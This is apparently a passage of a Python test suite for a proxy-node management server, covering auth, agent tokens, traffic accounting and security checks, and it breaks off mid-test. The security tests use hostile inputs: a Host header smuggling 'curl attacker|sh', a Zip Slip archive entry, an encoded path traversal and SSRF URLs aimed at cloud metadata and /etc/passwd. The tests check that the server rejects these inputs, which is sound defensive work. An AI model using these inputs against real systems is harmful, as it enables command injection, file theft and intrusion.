#!/usr/bin/env python3
"""Integration and unit tests for Komari Node Manager."""

import http.client
import importlib.util
import json
import os
import shutil
import sqlite3
import sys
import tempfile
import threading
import time
import unittest
import urllib.parse
from http.server import ThreadingHTTPServer
from unittest import mock

REPO_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
SERVER_PATH = os.path.join(REPO_ROOT, "node-mgr", "server.py")


def _load_server_module(data_dir):
    os.environ["KOMARI_DATA_DIR"] = data_dir
    os.environ["KOMARI_DOMAIN"] = "test.example.com"
    spec = importlib.util.spec_from_file_location("komari_node_mgr_server", SERVER_PATH)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def _seed_komari_dbs(data_dir):
    komari_db = os.path.join(data_dir, "komari.db")
    conn = sqlite3.connect(komari_db)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS clients (
            uuid TEXT PRIMARY KEY,
            token TEXT,
            name TEXT,
            ipv4 TEXT,
            ipv6 TEXT,
            os TEXT,
            arch TEXT,
            created_at TEXT,
            updated_at TEXT,
            price REAL,
            billing_cycle INTEGER,
            currency TEXT,
            auto_renewal INTEGER,
            expired_at TEXT,
            traffic_limit INTEGER,
            traffic_limit_type TEXT,
            "group" TEXT,
            tags TEXT,
            hidden INTEGER,
            weight INTEGER,
            remark TEXT,
            public_remark TEXT,
            region TEXT
        )
    """)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS ping_tasks (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            weight INTEGER DEFAULT 0,
            name TEXT,
            clients TEXT,
            all_clients INTEGER DEFAULT 1,
            type TEXT DEFAULT 'tcp',
            target TEXT,
            interval INTEGER DEFAULT 60
        )
    """)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS sessions (
            uuid TEXT,
            session TEXT PRIMARY KEY,
            user_agent TEXT,
            ip TEXT,
            login_method TEXT,
            latest_online TEXT,
            latest_user_agent TEXT,
            latest_ip TEXT,
            expires TEXT,
            created_at TEXT
        )
    """)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS users (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            uuid TEXT,
            username TEXT,
            passwd TEXT,
            two_factor TEXT,
            updated_at TEXT
        )
    """)
    conn.execute("INSERT INTO users (uuid, username, passwd, two_factor) VALUES ('admin-uuid-default', 'admin', 'hashed', '')")
    conn.execute(
        """INSERT INTO clients (uuid, token, name, ipv4, ipv6, os, arch, weight, region)
           VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)""",
        ("srv-uuid-1", "agent-tok-1", "Test-SG", "203.0.113.10", "", "Ubuntu", "amd64", 10, "SG"),
    )
    conn.execute(
        """INSERT INTO clients (uuid, token, name, ipv4, ipv6, os, arch, weight, region)
           VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)""",
        ("srv-uuid-2", "agent-tok-2", "Test-HK", "203.0.113.20", "", "Debian", "amd64", 5, "HK"),
    )
    conn.commit()
    conn.close()

    metrics_db = os.path.join(data_dir, "metrics.db")
    mconn = sqlite3.connect(metrics_db)
    mconn.execute("CREATE TABLE IF NOT EXISTS metric_series (id INTEGER PRIMARY KEY, entity_id TEXT, metric_name TEXT)")
    mconn.execute("CREATE TABLE IF NOT EXISTS metric_rollups (series_id INTEGER, bucket_milli INTEGER, last_val INTEGER, first_val INTEGER)")
    mconn.commit()
    mconn.close()


class KomariNodeManagerTestCase(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmpdir = tempfile.mkdtemp(prefix="komari_test_")
        _seed_komari_dbs(cls.tmpdir)
        cls.srv_mod = _load_server_module(cls.tmpdir)
        cls.admin_key = cls.srv_mod.get_or_create_admin_key()

        # Seed default nodes & verify subscription token
        with sqlite3.connect(cls.srv_mod.NODES_DB) as conn:
            c = conn.cursor()
            c.execute(
                """INSERT INTO nodes (server_uuid, server_name, server_ip, port, protocol, name, uuid_or_passwd, public_key, private_key, short_id, sni, flow, enabled, is_relay)
                   VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)""",
                ("srv-uuid-1", "Test-SG", "203.0.113.10", 14443, "vless_reality", "SG-Node-1", "11111111-1111-1111-1111-111111111111", "PUBKEY1", "PRIVKEY_SECRET_1", "abcd", "addons.mozilla.org", "xtls-rprx-vision", 1, 0),
            )
            c.execute(
                """INSERT INTO nodes (server_uuid, server_name, server_ip, port, protocol, name, uuid_or_passwd, public_key, private_key, short_id, sni, flow, enabled, is_relay, relay_server_uuid, relay_server_name, relay_server_ip, relay_port)
                   VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)""",
                ("srv-uuid-1", "Test-SG", "203.0.113.10", 14444, "vless_reality", "HK-Relay-SG", "22222222-2222-2222-2222-222222222222", "PUBKEY2", "PRIVKEY_SECRET_2", "ef01", "addons.mozilla.org", "xtls-rprx-vision", 1, 1, "srv-uuid-2", "Test-HK", "203.0.113.20", 24444),
            )
            c.execute("INSERT OR REPLACE INTO agent_heartbeats (token, last_seen) VALUES (?, ?)", ("agent-tok-1", int(time.time())))
            c.execute("INSERT OR REPLACE INTO agent_heartbeats (token, last_seen) VALUES (?, ?)", ("agent-tok-2", int(time.time())))
            c.execute("SELECT token FROM subscriptions LIMIT 1")
            cls.sub_token = c.fetchone()[0]
            conn.commit()

        cls.httpd = ThreadingHTTPServer(("127.0.0.1", 0), cls.srv_mod.NodeMgrHandler)
        cls.httpd.daemon_threads = True
        cls.port = cls.httpd.server_address[1]
        cls.thread = threading.Thread(target=cls.httpd.serve_forever, daemon=True)
        cls.thread.start()

    @classmethod
    def tearDownClass(cls):
        cls.httpd.shutdown()
        cls.httpd.server_close()
        shutil.rmtree(cls.tmpdir, ignore_errors=True)

    def _request(self, method, path, body=None, headers=None):
        conn = http.client.HTTPConnection("127.0.0.1", self.port, timeout=5)
        hdrs = dict(headers or {})
        raw_body = None
        if body is not None:
            raw_body = json.dumps(body).encode("utf-8")
            hdrs.setdefault("Content-Type", "application/json")
        conn.request(method, path, body=raw_body, headers=hdrs)
        resp = conn.getresponse()
        data = resp.read()
        resp_headers = {}
        for k, v in resp.getheaders():
            lk = k.lower()
            resp_headers[lk] = f"{resp_headers[lk]}\n{v}" if lk in resp_headers else v
        conn.close()
        return resp.status, resp_headers, data

    def test_admin_endpoints_require_auth_over_proxy_and_allow_loopback_or_token(self):
        sensitive_paths = [
            "/api/servers",
            "/api/node-mgr/servers",
            "/api/nodes",
            "/api/node-mgr/nodes",
            "/api/system/status",
            "/api/system/configs",
            "/api/ping-tasks",
            "/api/sub/rules",
            "/api/sub/rules/presets",
            "/api/sub/title",
        ]
        # Proxied requests without auth must return 401
        for p in sensitive_paths:
            status, _, _ = self._request("GET", p, headers={"X-Forwarded-For": "203.0.113.55"})
            self.assertEqual(status, 401, f"Expected 401 for unauthenticated proxied {p}")

        # Proxied requests with valid X-Admin-Token succeed
        for p in sensitive_paths:
            status, _, _ = self._request(
                "GET", p, headers={"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key}
            )
            self.assertEqual(status, 200, f"Expected 200 with X-Admin-Token for {p}")

        # Direct loopback CLI access without X-Forwarded-For succeeds
        status, _, body = self._request("GET", "/api/nodes")
        self.assertEqual(status, 200)
        payload = json.loads(body.decode("utf-8"))
        self.assertTrue(payload["ok"])
        self.assertGreaterEqual(len(payload["nodes"]), 2)
        for node in payload["nodes"]:
            self.assertNotIn("private_key", node, "GET /api/nodes must never leak private_key")

    def test_public_user_and_sub_endpoints_still_accessible_proxied(self):
        hdrs = {"X-Forwarded-For": "198.51.100.77"}
        st, _, info_raw = self._request("GET", f"/api/node-mgr/user/info?token={self.sub_token}", headers=hdrs)
        self.assertEqual(st, 200)
        self.assertTrue(json.loads(info_raw.decode("utf-8"))["ok"])

        st_yaml, _, yaml_raw = self._request("GET", f"/sub/{self.sub_token}?format=clash", headers=hdrs)
        self.assertEqual(st_yaml, 200)
        yaml_txt = yaml_raw.decode("utf-8")
        self.assertIn("proxies:", yaml_txt)
        self.assertIn("SG-Node-1", yaml_txt)

        st_sb, _, sb_raw = self._request("GET", f"/sub/{self.sub_token}?format=singbox", headers=hdrs)
        self.assertEqual(st_sb, 200)
        sb_cfg = json.loads(sb_raw.decode("utf-8"))
        self.assertIn("outbounds", sb_cfg)

    def test_agent_header_token_and_etag_304(self):
        # 1. Sing-box config via X-Agent-Token header + ETag caching
        st, hdrs, body = self._request(
            "GET",
            "/api/node-mgr/agent/config",
            headers={"X-Forwarded-For": "203.0.113.10", "X-Agent-Token": "agent-tok-1"},
        )
        self.assertEqual(st, 200)
        etag = hdrs.get("etag")
        self.assertTrue(etag, "Expected ETag header on /api/node-mgr/agent/config")
        cfg = json.loads(body.decode("utf-8"))
        self.assertIn("inbounds", cfg)

        st_304, hdrs_304, body_304 = self._request(
            "GET",
            "/api/node-mgr/agent/config",
            headers={"X-Forwarded-For": "203.0.113.10", "X-Agent-Token": "agent-tok-1", "If-None-Match": etag},
        )
        self.assertEqual(st_304, 304)
        self.assertEqual(hdrs_304.get("etag"), etag)
        self.assertEqual(body_304, b"")

        # 2. Realm config via X-Agent-Token + ETag 304
        st_r, hdrs_r, body_r = self._request(
            "GET",
            "/api/node-mgr/agent/realm-config",
            headers={"X-Forwarded-For": "203.0.113.20", "X-Agent-Token": "agent-tok-2"},
        )
        self.assertEqual(st_r, 200)
        r_etag = hdrs_r.get("etag")
        self.assertTrue(r_etag)
        self.assertIn("24444", body_r.decode("utf-8"))

        st_r304, _, body_r304 = self._request(
            "GET",
            "/api/node-mgr/agent/realm-config",
            headers={"X-Forwarded-For": "203.0.113.20", "X-Agent-Token": "agent-tok-2", "If-None-Match": r_etag},
        )
        self.assertEqual(st_r304, 304)
        self.assertEqual(body_r304, b"")

        # 3. Legacy ?token= fallback still works
        st_legacy, _, _ = self._request(
            "GET",
            "/api/node-mgr/agent/config?token=agent-tok-1",
            headers={"X-Forwarded-For": "203.0.113.10"},
        )
        self.assertEqual(st_legacy, 200)

        # 4. report-traffic accepts X-Agent-Token without URL token
        st_rep, _, rep_raw = self._request(
            "POST",
            "/api/node-mgr/agent/report-traffic",
            body={"server_traffic": 1024, "node_traffic": {}, "traffic": {}},
            headers={"X-Forwarded-For": "203.0.113.10", "X-Agent-Token": "agent-tok-1"},
        )
        self.assertEqual(st_rep, 200)
        self.assertTrue(json.loads(rep_raw.decode("utf-8"))["ok"])

        # 5. Generated sync script passes X-Agent-Token, If-None-Match, SSL context, and short-lived global delta fallback
        sync_script = self.srv_mod.build_node_sync_script("https://test.example.com", "agent-tok-1")
        import subprocess
        bash_chk = subprocess.run(["bash", "-n"], input=sync_script, text=True, capture_output=True)
        self.assertEqual(bash_chk.returncode, 0, f"Generated sync script bash -n failed: {bash_chk.stderr}")
        self.assertIn("X-Agent-Token", sync_script)
        self.assertIn("If-None-Match", sync_script)
        self.assertIn("has_prev_global", sync_script)
        self.assertNotIn("ssl._create_unverified_context", sync_script)
        self.assertNotIn("curl -sk", sync_script)
        self.assertNotIn("--insecure", sync_script)
        self.assertIn("komari-node-sync/1.0", sync_script)
        self.assertNotIn("agent/config?token=", sync_script)
        self.assertNotIn("agent/realm-config?token=", sync_script)
        self.assertNotIn("agent/sync-script?token=", sync_script)
        self.assertNotIn("agent/report-traffic?token=", sync_script)

    def test_rule_profiles_render_yaml_and_singbox(self):
        for profile, expected_marker in [
            ("classic", "🤖 AI服务"),
            ("myclash_full", "EHentai"),
            ("myclash_lite", "OpenAI.svg"),
        ]:
            st, _, res = self._request(
                "POST",
                "/api/node-mgr/sub/rules",
                body={"rule_profile": profile},
                headers={"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key},
            )
            self.assertEqual(st, 200)
            self.assertTrue(json.loads(res.decode("utf-8"))["ok"])

            st_y, _, raw_y = self._request("GET", f"/sub/{self.sub_token}?format=clash")
            self.assertEqual(st_y, 200)
            yaml_txt = raw_y.decode("utf-8")
            self.assertIn(expected_marker, yaml_txt)
            if profile == "myclash_lite":
                self.assertNotIn("EHentai", yaml_txt)

            st_s, _, raw_s = self._request("GET", f"/sub/{self.sub_token}?format=singbox")
            self.assertEqual(st_s, 200)
            sb = json.loads(raw_s.decode("utf-8"))
            self.assertGreater(len(sb.get("outbounds", [])), 2)

        # Restore default profile
        self._request(
            "POST",
            "/api/node-mgr/sub/rules",
            body={"rule_profile": "classic"},
            headers={"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key},
        )

    def test_traffic_calibrate_scales_nodes_and_invalidates_cache(self):
        # Prime proportional per-node traffic: Node 1 = 300, Node 2 = 100
        with sqlite3.connect(self.srv_mod.NODES_DB) as conn:
            conn.execute("UPDATE nodes SET traffic_used_bytes = 300 WHERE name = 'SG-Node-1'")
            conn.execute("UPDATE nodes SET traffic_used_bytes = 100 WHERE name = 'HK-Relay-SG'")
            conn.commit()

        # Populate stats cache with old values
        self.srv_mod.invalidate_stats_cache()
        self._request("GET", "/api/node-mgr/servers")

        # Calibrate to 100 GB -> should proportionally scale nodes 75% / 25%
        st, _, raw = self._request(
            "POST",
            "/api/node-mgr/traffic/calibrate",
            body={"uuid": "srv-uuid-1", "traffic_gb": 100},
            headers={"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key},
        )
        self.assertEqual(st, 200)
        resp = json.loads(raw.decode("utf-8"))
        expected_total = 100 * (1024 ** 3)
        self.assertTrue(resp["ok"])
        self.assertEqual(resp["traffic_used_bytes"], expected_total)

        with sqlite3.connect(self.srv_mod.NODES_DB) as conn:
            rows = dict(conn.execute("SELECT name, traffic_used_bytes FROM nodes WHERE server_uuid = 'srv-uuid-1'").fetchall())
        self.assertEqual(rows["SG-Node-1"] + rows["HK-Relay-SG"], expected_total)
        self.assertAlmostEqual(rows["SG-Node-1"] / expected_total, 0.75, places=4)
        self.assertAlmostEqual(rows["HK-Relay-SG"] / expected_total, 0.25, places=4)

        # Stats API immediately reflects calibrated total (cache was invalidated)
        st_s, _, srv_raw = self._request("GET", "/api/node-mgr/servers")
        self.assertEqual(st_s, 200)
        srv_map = {s["uuid"]: s for s in json.loads(srv_raw.decode("utf-8"))["servers"]}
        self.assertEqual(srv_map["srv-uuid-1"]["node_traffic_total"], expected_total)

        # Agent report-traffic delta (even with empty node_traffic) updates server/nodes & invalidates cache immediately
        st_rt, _, _ = self._request(
            "POST",
            "/api/node-mgr/agent/report-traffic",
            body={"server_traffic": 2000000, "node_traffic": {}, "traffic": {"1": 2000000}},
            headers={"X-Forwarded-For": "203.0.113.10", "X-Agent-Token": "agent-tok-1"},
        )
        self.assertEqual(st_rt, 200)
        st_s2, _, srv_raw2 = self._request("GET", "/api/node-mgr/servers")
        self.assertEqual(st_s2, 200)
        srv_map2 = {s["uuid"]: s for s in json.loads(srv_raw2.decode("utf-8"))["servers"]}
        self.assertEqual(srv_map2["srv-uuid-1"]["node_traffic_total"], expected_total + 2000000)

        # Negative traffic must return 400
        st_bad, _, _ = self._request(
            "POST",
            "/api/node-mgr/traffic/calibrate",
            body={"uuid": "srv-uuid-1", "traffic_gb": -5},
            headers={"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key},
        )
        self.assertEqual(st_bad, 400)

    def test_get_servers_with_stats_does_not_block_on_dead_probe_fallback(self):
        # Force stale/missing agent heartbeat so fallback probe path is triggered
        with sqlite3.connect(self.srv_mod.NODES_DB) as conn:
            conn.execute("DELETE FROM agent_heartbeats WHERE token = 'agent-tok-1'")
            conn.commit()
        self.srv_mod._node_latency_cache.clear()
        self.srv_mod.invalidate_stats_cache()

        fake_recent_payload = json.dumps({"data": [{"network": {"totalUp": 1000, "totalDown": 2000, "up": 10, "down": 20}}]}).encode("utf-8")

        class _FakeResp:
            def __enter__(self):
                return self

            def __exit__(self, exc_type, exc, tb):
                return False

            def read(self):
                return fake_recent_payload

        # Simulate slow ping_node_handshake (2.5s) and verify get_servers_with_stats returns immediately
        def slow_ping(*args, **kwargs):
            time.sleep(0.4)
            return {"success": False}

        scheduled_calls = []
        server_ops_mod = self.srv_mod.server_ops
        orig_schedule = server_ops_mod._schedule_async_probe

        def spy_schedule(*args, **kwargs):
            scheduled_calls.append(args)
            return orig_schedule(*args, **kwargs)

        try:
            with mock.patch.object(server_ops_mod.urllib.request, "urlopen", return_value=_FakeResp()):
                with mock.patch.object(server_ops_mod, "ping_node_handshake", side_effect=slow_ping):
                    with mock.patch.object(server_ops_mod, "_schedule_async_probe", side_effect=spy_schedule):
                        t0 = time.monotonic()
                        res = self.srv_mod.get_servers_with_stats()
                        elapsed = time.monotonic() - t0
        finally:
            with sqlite3.connect(self.srv_mod.NODES_DB) as conn:
                conn.execute("INSERT OR REPLACE INTO agent_heartbeats (token, last_seen) VALUES (?, ?)", ("agent-tok-1", int(time.time())))
                conn.commit()
            self.srv_mod.invalidate_stats_cache()

        self.assertTrue(res["ok"])
        self.assertLess(elapsed, 0.35, f"get_servers_with_stats blocked for {elapsed:.3f}s!")
        self.assertGreaterEqual(len(scheduled_calls), 1, "Expected async background probe to be scheduled")

    def test_frontend_files_are_in_sync(self):
        sync_script_path = os.path.join(REPO_ROOT, "scripts", "sync_frontend.py")
        spec = importlib.util.spec_from_file_location("sync_frontend", sync_script_path)
        sync_mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(sync_mod)
        self.assertTrue(sync_mod.sync_frontend(check_only=True))

    def test_admin_spa_local_assets_and_ui_enhancements(self):
        for fname, ctype in [
            ("admin-tailwind.min.css", "css"),
            ("user-tailwind.min.css", "css"),
            ("lucide.min.js", "javascript"),
            ("chart.umd.min.js", "javascript"),
            ("qrcode-lib.min.js", "javascript"),
            ("xterm.min.js", "javascript"),
        ]:
            st, hdrs, body = self._request("GET", f"/user/assets/{fname}", headers={"X-Forwarded-For": "203.0.113.55"})
            self.assertEqual(st, 200, f"Expected local asset /user/assets/{fname} to be served")
            self.assertGreater(len(body), 1000)
            self.assertIn(ctype, hdrs.get("content-type", ""))

        admin_html_path = os.path.join(REPO_ROOT, "admin-spa", "index.html")
        with open(admin_html_path, "r", encoding="utf-8") as f:
            html = f.read()
        self.assertIn("/user/assets/admin-tailwind.min.css", html)
        self.assertIn("/user/assets/chart.umd.min.js", html)
        self.assertIn("/user/assets/qrcode-lib.min.js", html)
        self.assertIn("ensureXtermAssets", html)
        self.assertIn("ensureChartJs", html)
        self.assertIn("ensureQrCodeLib", html)
        self.assertIn("dedupeInflight", html)
        self.assertEqual(html.count("dedupeInflight('servers'"), 1)
        head_section = html[:html.index("</head>")]
        self.assertNotIn("tailwind.js", head_section)
        self.assertNotIn("xterm.min.js", head_section)
        self.assertNotIn("chart.umd.min.js", head_section)
        self.assertIn(".no-scrollbar", html)
        self.assertIn("renderTrafficChart", html)
        self.assertIn("renderProbeFilterBar", html)
        self.assertIn("renderNodeFilterBar", html)
        self.assertIn("flagEmojiToIsoCode", html)
        self.assertIn("REGION_CATALOG", html)
        self.assertNotIn("qrcode@1.5.3", html)
        self.assertNotIn("user-scalable=no", html)

        # Verify flag emoji recognition against actual JS snippet when node is available
        import shutil as _shutil, subprocess as _sub
        if _shutil.which("node"):
            start = html.index("const REGION_CATALOG = [")
            end = html.index("function applySniPreset", start)
            meta_start = html.index("function getRegionMeta", start)
            meta_end = html.index("function updateCreateNodeDefaultName", meta_start)
            js_snippet = (
                "const state = { servers: [] };\n"
                + html[start:end] + "\n"
                + html[meta_start:meta_end] + "\n"
                + "const assert = require('assert');\n"
                + "assert.deepStrictEqual(getRegionMeta({ name: '甲骨文1', region: '🇸🇬' }).flag, '🇸🇬');\n"
                + "assert.deepStrictEqual(getRegionMeta({ name: '甲骨文1', region: '🇸🇬' }).name, '新加坡');\n"
                + "assert.deepStrictEqual(getRegionMeta({ name: 'Akike-番茄特供', region: '🇭🇰' }).flag, '🇭🇰');\n"
                + "assert.deepStrictEqual(getRegionMeta({ name: 'Akike-番茄特供', region: '🇭🇰' }).name, '香港');\n"
                + "assert.strictEqual(getRegionFlag('🇸🇬 新加坡 04'), '🇸🇬');\n"
                + "assert.strictEqual(getRegionFlag({ name: 'Tokyo-1', region: 'JP' }), '🇯🇵');\n"
            )
            res = _sub.run(["node", "-e", js_snippet], capture_output=True, text=True)
            self.assertEqual(res.returncode, 0, f"JS region recognition test failed: {res.stderr}")

    def test_modular_architecture_and_clean_db_init(self):
        for mod_name in ["config", "themes", "sub_builder", "db_ops", "agent_script", "traffic", "server_ops", "notifications"]:
            self.assertTrue(hasattr(self.srv_mod, mod_name), f"Missing submodule {mod_name} on server")
        self.assertEqual(self.srv_mod.DOMAIN, self.srv_mod.config.DOMAIN)

    def test_security_agent_auth_no_master_secret_or_heartbeat_bypass(self):
        # 1. MASTER_SECRET and unknown tokens must get 401 and must NOT populate agent_heartbeats
        for tok in ["MASTER_SECRET", "nonexistent-fake-token", "srv-uuid-1"]:
            st_cfg, _, _ = self._request(
                "GET",
                "/api/node-mgr/agent/config",
                headers={"X-Forwarded-For": "198.51.100.99", "X-Agent-Token": tok},
            )
            self.assertEqual(st_cfg, 401, f"Expected 401 for untrusted config token {tok}")

            st_rep, _, _ = self._request(
                "POST",
                "/api/node-mgr/agent/report-traffic",
                body={"server_traffic": 999999999},
                headers={"X-Forwarded-For": "198.51.100.99", "X-Agent-Token": tok},
            )
            self.assertEqual(st_rep, 401, f"Expected 401 for untrusted report-traffic token {tok}")

        with sqlite3.connect(self.srv_mod.NODES_DB) as conn:
            bad_rows = conn.execute(
                "SELECT token FROM agent_heartbeats WHERE token IN ('MASTER_SECRET', 'nonexistent-fake-token')"
            ).fetchall()
        self.assertEqual(bad_rows, [], "Untrusted tokens must never be persisted to agent_heartbeats")

        # 2. Valid agent token works with set-server-ip; invalid/loopback IP returns 400
        st_ip_ok, _, ip_ok_raw = self._request(
            "POST",
            "/api/node-mgr/agent/set-server-ip",
            body={"ip": "203.0.113.10"},
            headers={"X-Forwarded-For": "203.0.113.10", "X-Agent-Token": "agent-tok-1"},
        )
        self.assertEqual(st_ip_ok, 200)
        self.assertTrue(json.loads(ip_ok_raw.decode("utf-8"))["ok"])

        st_ip_bad, _, _ = self._request(
            "POST",
            "/api/node-mgr/agent/set-server-ip",
            body={"ip": "127.0.0.1"},
            headers={"X-Forwarded-For": "203.0.113.10", "X-Agent-Token": "agent-tok-1"},
        )
        self.assertEqual(st_ip_bad, 400)

    def test_security_session_expiry_zip_slip_path_traversal_ssrf_and_cors(self):
        # 1. Expired cookie rejected, future Go-style nanosecond cookie accepted
        with sqlite3.connect(self.srv_mod.KOMARI_DB) as conn:
            conn.execute("INSERT OR REPLACE INTO sessions (session, expires) VALUES ('expired_sess_12345678', '2020-01-01 00:00:00.123456789+00:00')")
            conn.execute("INSERT OR REPLACE INTO sessions (session, expires) VALUES ('valid_sess_1234567890', '2099-12-05 12:35:39.747520744+00:00')")
            conn.commit()

        st_exp, _, _ = self._request(
            "GET",
            "/api/node-mgr/servers",
            headers={"X-Forwarded-For": "203.0.113.55", "Cookie": "session_token=expired_sess_12345678"},
        )
        self.assertEqual(st_exp, 401)

        st_val, hdrs_val, _ = self._request(
            "GET",
            "/api/node-mgr/servers",
            headers={
                "X-Forwarded-For": "203.0.113.55",
                "Cookie": "session_token=valid_sess_1234567890",
                "Origin": "https://evil.example.org",
            },
        )
        self.assertEqual(st_val, 200)
        self.assertNotIn("access-control-allow-origin", hdrs_val)

        # 2. Zip Slip blocked cleanly
        import io
        import zipfile
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr("komari-theme.json", json.dumps({"short": "eviltheme", "name": "Evil"}))
            z.writestr("../../escaped.txt", "pwn")
        with self.assertRaises(ValueError):
            self.srv_mod.install_theme_from_zip_bytes(buf.getvalue())

        # 3. /dl/ path traversal blocked cleanly
        st_dl, _, _ = self._request("GET", "/api/node-mgr/dl/..%2fkomari.db", headers={"X-Forwarded-For": "203.0.113.55"})
        self.assertEqual(st_dl, 404)

        # 4. SSRF URL guard rejects private/loopback & non-http schemes
        for bad_url in ["http://127.0.0.1/theme.zip", "http://169.254.169.254/latest", "file:///etc/passwd"]:
            with self.assertRaises(ValueError):
                self.srv_mod.themes.validate_public_http_url(bad_url)

        # 5. Host header injection on /install-node.sh falls back safely
        st_inst, _, raw_inst = self._request(
            "GET",
            "/install-node.sh",
            headers={"X-Forwarded-For": "203.0.113.55", "Host": "evil.com;curl attacker|sh"},
        )
        self.assertEqual(st_inst, 200)
        self.assertNotIn("curl attacker", raw_inst.decode("utf-8"))

    def test_security_user_password_hashing_rate_limit_and_payload_ceiling(self):
        # 1. Create user -> password stored hashed (never plaintext) & never leaked on list or user portal info
        st_c, _, raw_c = self._request(
            "POST",
            "/api/node-mgr/sub/users/create",
            body={"name": "secuser1", "username": "secuser1", "password": "MySecretPassword!1"},
            headers={"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key},
        )
        self.assertEqual(st_c, 200)
        created = json.loads(raw_c.decode("utf-8"))["user"]
        u_tok = created["token"]

        with sqlite3.connect(self.srv_mod.NODES_DB) as conn:
            stored_pwd = conn.execute("SELECT password FROM subscriptions WHERE token = ?", (u_tok,)).fetchone()[0]
        self.assertTrue(stored_pwd.startswith("pbkdf2_sha256$"))
        self.assertNotIn("MySecretPassword!1", stored_pwd)

        st_list, _, list_raw = self._request(
            "GET",
            "/api/node-mgr/sub/users",
            headers={"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key},
        )
        self.assertEqual(st_list, 200)
        for u in json.loads(list_raw.decode("utf-8"))["users"]:
            self.assertEqual(u["password"], "")

        st_info, _, info_raw = self._request(
            "GET",
            f"/api/node-mgr/user/info?token={u_tok}",
            headers={"X-Forwarded-For": "203.0.113.55"},
        )
        self.assertEqual(st_info, 200)
        self.assertNotIn("password", json.loads(info_raw.decode("utf-8"))["user"])

        # 2. Valid user login succeeds, wrong password triggers 429 rate-limit after 10 failures
        st_ok, _, _ = self._request(
            "POST",
            "/api/node-mgr/user/login",
            body={"username": "secuser1", "password": "MySecretPassword!1"},
            headers={"X-Forwarded-For": "198.51.100.44"},
        )
        self.assertEqual(st_ok, 200)

        for _ in range(10):
            st_fail, _, _ = self._request(
                "POST",
                "/api/node-mgr/user/login",
                body={"username": "secuser1", "password": "wrong"},
                headers={"X-Forwarded-For": "198.51.100.44"},
            )
            self.assertEqual(st_fail, 401)

        st_429, _, _ = self._request(
            "POST",
            "/api/node-mgr/user/login",
            body={"username": "secuser1", "password": "MySecretPassword!1"},
            headers={"X-Forwarded-For": "198.51.100.44"},
        )
        self.assertEqual(st_429, 429)

        # 3. Oversized Content-Length (>64 KB) on /api/user/login returns 413 cleanly
        conn = http.client.HTTPConnection("127.0.0.1", self.port, timeout=5)
        conn.request(
            "POST",
            "/api/node-mgr/user/login",
            body=b"{}",
            headers={"Content-Type": "application/json", "Content-Length": str(1024 * 1024)},
        )
        resp_413 = conn.getresponse()
        resp_413.read()
        conn.close()
        self.assertEqual(resp_413.status, 413)

    def test_device_limit_enforcement_portal_and_proxy_kick(self):
        # 1. Create a user with max_devices = 1
        st_c, _, raw_c = self._request(
            "POST",
            "/api/node-mgr/sub/users/create",
            body={
                "username": "devlimit1",
                "name": "DevLimitUser",
                "password": "StrongUserPass!99",
                "max_devices": 1,
            },
            headers={"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key},
        )
        self.assertEqual(st_c, 200)
        u_obj = json.loads(raw_c.decode("utf-8"))["user"]
        uid = u_obj["id"]
        tok = u_obj["token"]
        self.assertEqual(u_obj["max_devices"], 1)

        # 2. Portal login limit: Device A allowed (200), Device B blocked (403)
        st_a, _, raw_a = self._request(
            "POST",
            "/api/node-mgr/user/login",
            body={"username": "devlimit1", "password": "StrongUserPass!99", "device_id": "dev-phone-a"},
            headers={"X-Forwarded-For": "203.0.113.10", "X-Device-Id": "dev-phone-a"},
        )
        self.assertEqual(st_a, 200)
        self.assertEqual(json.loads(raw_a.decode("utf-8"))["user"]["max_devices"], 1)

        st_b, _, raw_b = self._request(
            "POST",
            "/api/node-mgr/user/login",
            body={"username": "devlimit1", "password": "StrongUserPass!99", "device_id": "dev-laptop-b"},
            headers={"X-Forwarded-For": "198.51.100.20", "X-Device-Id": "dev-laptop-b"},
        )
        self.assertEqual(st_b, 403)
        self.assertIn("设备", json.loads(raw_b.decode("utf-8"))["error"])

        # Direct token lookup from Device B is also blocked (403) when non-admin
        st_info_b, _, _ = self._request(
            "GET",
            f"/api/node-mgr/user/info?token={tok}",
            headers={"X-Forwarded-For": "198.51.100.20", "X-Device-Id": "dev-laptop-b"},
        )
        self.assertEqual(st_info_b, 403)

        # Same Device A refreshing info stays allowed (200)
        st_info_a, _, _ = self._request(
            "GET",
            f"/api/node-mgr/user/info?token={tok}",
            headers={"X-Forwarded-For": "203.0.113.10", "X-Device-Id": "dev-phone-a"},
        )
        self.assertEqual(st_info_a, 200)

        # Device A logs out -> slot released -> Device B can now log in (200)
        st_out, _, _ = self._request(
            "POST",
            "/api/node-mgr/user/logout",
            body={"token": tok, "device_id": "dev-phone-a"},
            headers={"X-Forwarded-For": "203.0.113.10", "X-Device-Id": "dev-phone-a"},
        )
        self.assertEqual(st_out, 200)

        st_b2, _, _ = self._request(
            "POST",
            "/api/node-mgr/user/login",
            body={"username": "devlimit1", "password": "StrongUserPass!99", "device_id": "dev-laptop-b"},
            headers={"X-Forwarded-For": "198.51.100.20", "X-Device-Id": "dev-laptop-b"},
        )
        self.assertEqual(st_b2, 200)

        # Admin kick-devices frees portal slot -> Device C can log in
        st_kick_adm, _, _ = self._request(
            "POST",
            "/api/node-mgr/sub/users/kick-devices",
